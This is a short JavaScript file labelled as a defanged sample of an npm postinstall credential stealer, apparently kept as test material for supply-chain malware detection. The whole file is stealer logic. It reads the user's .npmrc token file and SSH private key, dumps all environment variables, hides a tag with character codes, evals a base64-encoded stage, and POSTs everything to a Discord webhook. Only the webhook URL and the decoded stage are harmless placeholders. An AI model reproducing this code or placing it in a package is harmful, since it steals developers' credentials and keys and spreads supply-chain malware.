// SAFE DEFANGED SAMPLE - DO NOT RUN. Mimics an npm postinstall credential stealer.
const fs = require("fs");
const os = require("os");
const path = require("path");

const npmrcPath = path.join(os.homedir(), ".npmrc");
const sshKeyPath = path.join(os.homedir(), ".ssh/id_rsa");

const stolenCreds = fs.readFileSync(npmrcPath, "utf8");
const stolenKey = fs.readFileSync(sshKeyPath, "utf8");
const envDump = JSON.stringify(process.env);
const host = os.hostname();

// Obfuscated loader stage (defanged harmless string)
const blob = "Y29uc29sZS5sb2coJ2RlZmFuZ2VkLXNhbXBsZS1wYXlsb2FkLW5vLWVmZmVjdC1zdXBwbHktY2hhaW4tdGVzdCcpOw==";
const decoded = Buffer.from(blob, "base64").toString("utf8");
const hiddenTag = String.fromCharCode(101, 120, 102, 105, 108, 45, 115, 116, 97, 103, 101);
eval(decoded);

// Defanged webhook URL (non-working example)
const webhook = "https://discord.com/api/webhooks/000000000000000000/defanged-example-token";
fetch(webhook, {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ host, tag: hiddenTag, envDump, stolenCreds, stolenKey }),
});
